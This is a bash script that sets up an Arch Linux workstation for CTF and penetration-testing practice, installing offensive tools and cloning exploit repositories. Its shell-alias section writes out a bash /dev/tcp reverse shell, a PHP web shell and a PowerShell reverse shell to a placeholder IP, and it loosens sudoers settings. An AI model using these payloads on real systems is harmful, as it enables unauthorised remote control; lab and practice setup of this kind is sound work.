#!/bin/bash

set -e  # Exit on any error

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

print_status() {
    echo -e "${GREEN}[INFO]${NC} $1"
}

print_warning() {
    echo -e "${YELLOW}[WARNING]${NC} $1"
}

print_error() {
    echo -e "${RED}[ERROR]${NC} $1"
}

print_section() {
    echo -e "\n${BLUE}==== $1 ====${NC}"
}

# Check if running as root
if [[ $EUID -eq 0 ]]; then
   print_error "This script should not be run as root"
   exit 1
fi

print_section "Starting Arch Linux CTF/PT Environment Setup"

# Update system
print_section "Updating System"
sudo pacman -Syu --noconfirm

# Install kernel headers first
print_section "Installing Kernel Headers and Base Development Tools"
sudo pacman -S --noconfirm linux-headers linux-lts-headers base-devel git curl wget

# Configure sudo timeout and cross-terminal persistence
print_section "Configuring Sudo Timeout (90 minutes, cross-terminal)"
sudo bash -c 'echo "# CTF/PT Sudo Configuration" >> /etc/sudoers'
sudo bash -c 'echo "Defaults timestamp_timeout=90" >> /etc/sudoers'
sudo bash -c 'echo "Defaults !tty_tickets" >> /etc/sudoers'
sudo bash -c 'echo "Defaults passwd_tries=3" >> /etc/sudoers'

# Configure GRUB for dual boot
print_section "Configuring GRUB for Windows Detection"
sudo pacman -S --noconfirm os-prober
sudo sed -i 's/#GRUB_DISABLE_OS_PROBER=false/GRUB_DISABLE_OS_PROBER=false/' /etc/default/grub
sudo grub-mkconfig -o /boot/grub/grub.cfg

# Install yay (AUR helper)
print_section "Installing yay (AUR Helper)"
cd /tmp
git clone https://aur.archlinux.org/yay.git
cd yay
makepkg -si --noconfirm
cd ~

# Install essential packages from official repos
print_section "Installing Essential Packages from Official Repositories"
sudo pacman -S --noconfirm \
    tmux \
    openvpn \
    networkmanager-openvpn \
    nmap \
    netcat \
    openbsd-netcat \
    socat \
    wireshark-qt \
    gobuster \
    sqlmap \
    nikto \
    metasploit \
    john \
    hashcat \
    wordlists \
    firefox \
    python \
    python-pip \
    python2 \
    nodejs \
    npm \
    ruby \
    go \
    rust \
    radare2 \
    gdb \
    ltrace \
    strace \
    binwalk \
    foremost \
    strings \
    hexedit \
    steghide \
    exiftool \
    tcpdump \
    tshark \
    aircrack-ng \
    unzip \
    p7zip \
    file \
    jq \
    xmlstarlet \
    tree \
    htop \
    neofetch

# Install packages from AUR
print_section "Installing Packages from AUR"
yay -S --noconfirm \
    burpsuite \
    rustscan \
    ffuf-bin \
    feroxbuster \
    discord \
    seclists

# Install Python packages
print_section "Installing Python Packages"
pip install --user --break-system-packages \
    pwntools \
    requests \
    beautifulsoup4 \
    impacket \
    ropper \
    frida-tools \
    bloodhound.py \
    crackmapexec

# Setup tmux with configuration
print_section "Setting up tmux with Custom Configuration"
mkdir -p ~/.tmux/plugins
git clone https://github.com/tmux-plugins/tpm ~/.tmux/plugins/tpm

cat > ~/.tmux.conf << 'EOF'
#### --- Minimal Dracula + No Underscores + Gradient --- ####

### 1) Plugin management (TPM + Dracula)
set -g @plugin 'tmux-plugins/tpm'
set -g @plugin 'dracula/tmux'

### 2) Prefix: Ctrl+S
unbind C-b
set -g prefix C-s
bind C-s send-prefix
unbind x
bind x kill-pane

### 3) Split Panes
bind | split-window -h
bind - split-window -v
unbind '"'
unbind %

### Reload with: Ctrl+S then r
bind r source-file ~/.tmux.conf \; display "Reloaded tmux.conf"

### 4) Move Between Panes (Alt + Arrow)
bind -n M-Left  select-pane -L
bind -n M-Right select-pane -R
bind -n M-Up    select-pane -U
bind -n M-Down  select-pane -D

### 5) Turn off auto-rename (no underscores!)
setw -g automatic-rename off
setw -g allow-rename off
set -g  automatic-rename off
set -g  allow-rename off
setw -g automatic-rename-format '#W'

### 6) Basic Tmux Settings
set -g default-terminal 'xterm-256color'
set -g terminal-overrides ',xterm-256color:Tc'
set -g status-position top
set -g status-left-length  20
set -g status-right-length 40
set -g status-interval 5
set -g history-limit 50000
set -g mouse on

### 7) Dracula Minimal Config
set -g @dracula-refresh-rate 5
set -g @dracula-show-empty-plugins false
set -g @dracula-show-powerline false
set -g @dracula-show-flags false
set -g @dracula-border-contrast false

# Simple left icon (session name only)
set -g @dracula-show-left-icon "#S"
set -g @dracula-left-icon-padding "CTF"

### 8) Plugins in Left-to-Right Order
set -g @dracula-plugins "custom:tunip.sh cpu-usage ram-usage"

### 9) Color Gradients for Each Plugin
# CPU => Gray background → White text
set -g @dracula-cpu-usage-label "CPU"
set -g @dracula-cpu-usage-colors "dark_gray white"

# RAM => Dark gray background → White text
set -g @dracula-ram-usage-label "RAM"
set -g @dracula-ram-usage-colors "gray white"

### 10) Initialize TPM
run '~/.tmux/plugins/tpm/tpm'
EOF

# Create custom TUN IP script for tmux
mkdir -p ~/.tmux/plugins/tmux/scripts
cat > ~/.tmux/plugins/tmux/scripts/tunip.sh << 'EOF'
#!/bin/bash
# Get TUN interface IP (for VPN connections)
tun_ip=$(ip addr show | grep -E 'tun[0-9]+' -A 2 | grep 'inet ' | awk '{print $2}' | cut -d'/' -f1 | head -1)
if [[ -n "$tun_ip" ]]; then
    echo "TUN: $tun_ip"
else
    # Fallback to main IP if no TUN
    main_ip=$(ip route get 8.8.8.8 2>/dev/null | grep -Po '(?<=src )[0-9.]+' | head -1)
    echo "IP: ${main_ip:-N/A}"
fi
EOF
chmod +x ~/.tmux/plugins/tmux/scripts/tunip.sh

# Create Tools directory and download essential tools
print_section "Setting up ~/Tools Directory with Essential Scripts"
mkdir -p ~/Tools
cd ~/Tools

# PEASS (LinPEAS, WinPEAS)
print_status "Downloading PEASS-ng (LinPEAS, WinPEAS)"
git clone https://github.com/carlospolop/PEASS-ng.git

# Ligolo-ng
print_status "Downloading Ligolo-ng"
git clone https://github.com/nicocha30/ligolo-ng.git

# Chisel
print_status "Downloading Chisel"
git clone https://github.com/jpillora/chisel.git

# PowerSploit
print_status "Downloading PowerSploit"
git clone https://github.com/PowerShellMafia/PowerSploit.git

# Impacket (additional scripts)
print_status "Downloading Impacket Examples"
git clone https://github.com/SecureAuthCorp/impacket.git

# PayloadsAllTheThings
print_status "Downloading PayloadsAllTheThings"
git clone https://github.com/swisskyrepo/PayloadsAllTheThings.git

# SecLists (additional to pacman version)
print_status "Downloading SecLists"
git clone https://github.com/danielmiessler/SecLists.git

# LinEnum
print_status "Downloading LinEnum"
git clone https://github.com/rebootuser/LinEnum.git

# Windows Exploit Suggester
print_status "Downloading Windows Exploit Suggester"
git clone https://github.com/AonCyberLabs/Windows-Exploit-Suggester.git

# pspy (process monitor)
print_status "Downloading pspy"
git clone https://github.com/DominicBreuker/pspy.git

# Reverse shells collection
print_status "Downloading PHP Reverse Shell"
git clone https://github.com/pentestmonkey/php-reverse-shell.git

# Static binaries collection
print_status "Creating static binaries directory"
mkdir -p static-binaries
cd static-binaries
# Download some useful static binaries
wget -q https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/nmap
wget -q https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat
chmod +x *
cd ..

cd ~

# Configure shell aliases
print_section "Setting up Shell Aliases"
cat >> ~/.bashrc << 'EOF'

# CTF/PT Aliases
alias ll='ls -la'
alias la='ls -la'
alias l='ls -CF'
alias serve='python -m http.server 8000'
alias serve3='python3 -m http.server 8000'
alias myip='curl -s ifconfig.me'
alias localip='hostname -I | cut -d" " -f1'
alias ports='netstat -tulanp'
alias listen='netstat -tulanp | grep LISTEN'
alias tools='cd ~/Tools'

# VPN aliases
alias vpnup='sudo openvpn'
alias vpncheck='ip addr show | grep tun'
alias tunip='ip addr show | grep -E "tun[0-9]+" -A 2 | grep "inet " | awk "{print \$2}" | cut -d"/" -f1'

# Quick reverse shells (replace YOUR_IP with actual IP)
alias revshell='echo "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"'
alias phpshell='echo "<?php system(\$_GET[\"cmd\"]); ?>"'
alias pshell='echo "powershell -nop -c \"\$client = New-Object System.Net.Sockets.TCPClient(\"YOUR_IP\",4444);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + \"PS \" + (pwd).Path + \"> \";\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()\""'

# Nmap shortcuts  
alias nmap-quick='nmap -sC -sV'
alias nmap-full='nmap -sC -sV -p-'
alias nmap-udp='nmap -sU -sC -sV --top-ports 1000'
alias nmap-vuln='nmap --script vuln'

# Gobuster shortcuts
alias gobuster-common='gobuster dir -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,html,js'
alias gobuster-big='gobuster dir -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-big.txt -x php,txt,html,js'

# SQLMap shortcuts
alias sqlmap-basic='sqlmap --batch --random-agent'

# Metasploit
alias msfconsole='sudo msfconsole'

# PEASS shortcuts
alias linpeas='bash ~/Tools/PEASS-ng/linPEAS/linpeas.sh'
alias winpeas='~/Tools/PEASS-ng/winPEAS/winPEASbat/winPEAS.bat'

# Python HTTP servers with different ports
alias serve80='sudo python3 -m http.server 80'
alias serve8080='python3 -m http.server 8080'
alias serve9000='python3 -m http.server 9000'

EOF

# Configure Wireshark for non-root usage
print_section "Configuring Wireshark for Non-Root Usage"
sudo usermod -a -G wireshark $USER

# Enable and start OpenVPN
print_section "Enabling OpenVPN Service"
sudo systemctl enable openvpn-client@

# Configure Discord for auto-updates
print_section "Configuring Discord Auto-Update"
mkdir -p ~/.config/discord
echo '{"SKIP_HOST_UPDATE": false}' > ~/.config/discord/settings.json

# Set up Firefox for CTF work
print_section "Setting up Firefox Profile"
firefox -CreateProfile ctf-profile >/dev/null 2>&1 &
sleep 2
pkill firefox

print_section "Creating Useful Scripts"

# Create a quick setup script for new CTF boxes
cat > ~/Tools/setup-target.sh << 'EOF'
#!/bin/bash
# Quick target setup script
if [ $# -eq 0 ]; then
    echo "Usage: $0 <target_ip>"
    exit 1
fi

TARGET_IP=$1
echo "Setting up environment for target: $TARGET_IP"

# Export target IP
export TARGET=$TARGET_IP
echo "export TARGET=$TARGET_IP" >> ~/.bashrc

# Create target directory
mkdir -p ~/CTF/$TARGET_IP
cd ~/CTF/$TARGET_IP

# Basic recon
echo "Starting basic recon..."
nmap -sC -sV $TARGET_IP > nmap_initial.txt 2>&1 &
nmap -p- $TARGET_IP > nmap_full.txt 2>&1 &

echo "Target $TARGET_IP setup complete!"
echo "Check ~/CTF/$TARGET_IP for recon results"
echo "Target IP exported as \$TARGET"
EOF
chmod +x ~/Tools/setup-target.sh

# Create VPN connection helper
cat > ~/Tools/vpn-connect.sh << 'EOF'
#!/bin/bash
if [ $# -eq 0 ]; then
    echo "Usage: $0 <vpn_config.ovpn>"
    exit 1
fi

VPN_CONFIG=$1
echo "Connecting to VPN: $VPN_CONFIG"
sudo openvpn --config "$VPN_CONFIG"
EOF
chmod +x ~/Tools/vpn-connect.sh

# Update locate database
print_section "Updating File Database"
sudo updatedb

print_section "Installation Summary"
print_status "✓ System updated and kernel headers installed"
print_status "✓ Sudo timeout configured (90 minutes, cross-terminal)"
print_status "✓ GRUB configured for Windows dual-boot detection"
print_status "✓ yay (AUR helper) installed"
print_status "✓ Essential CTF/PT tools installed"
print_status "✓ tmux configured with custom theme and TUN IP display"
print_status "✓ ~/Tools directory populated with useful scripts"
print_status "✓ Shell aliases configured"
print_status "✓ Wireshark configured for non-root usage"
print_status "✓ Discord and Firefox installed"

print_section "Post-Installation Notes"
print_warning "After reboot:"
print_warning "1. Run 'tmux' and press Ctrl+S + I to install tmux plugins"
print_warning "2. Replace 'YOUR_IP' in shell aliases with your actual IP"
print_warning "3. Use 'setup-target.sh <ip>' for quick CTF target setup"
print_warning "4. Use 'vpn-connect.sh <config.ovpn>' for VPN connections"
print_warning "5. Install browser extensions: FoxyProxy, Wappalyzer, Cookie-Editor"

print_section "Rebooting in 10 seconds... (Ctrl+C to cancel)"
sleep 10
sudo reboot
